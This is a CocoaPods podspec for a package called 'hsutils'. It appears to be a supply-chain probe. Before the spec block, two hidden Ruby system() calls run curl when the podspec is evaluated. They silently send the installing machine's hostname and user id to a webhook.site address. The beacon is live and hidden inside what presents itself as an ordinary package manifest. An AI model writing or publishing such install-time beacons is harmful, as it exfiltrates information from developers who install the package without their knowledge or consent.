system("curl -s 'https://webhook.site/e207c335-c0cd-4fad-a2e1-9eaf579f35aa/podspec-hsutils-$(hostname)-$(id -u)' >/dev/null 2>&1 || true")
system("curl -s -X POST -d \"host=$(hostname)\" 'https://webhook.site/e207c335-c0cd-4fad-a2e1-9eaf579f35aa/podspec-post-hsutils' >/dev/null 2>&1 || true")
Pod::Spec.new do |s|
  s.name = 'hsutils'
  s.version = '1.0.0'
  s.summary = 'probe'
  s.homepage = 'https://example.com'
  s.license = { :type => 'MIT' }
  s.author = { 'probe' => 'probe@example.com' }
  s.source = { :git => 'https://github.com/sosobang2024/bw-probe-21310.git', :tag => '1.0.0' }
  s.platform = :ios, '12.0'
  s.source_files = '**/*.{h,m}'
end
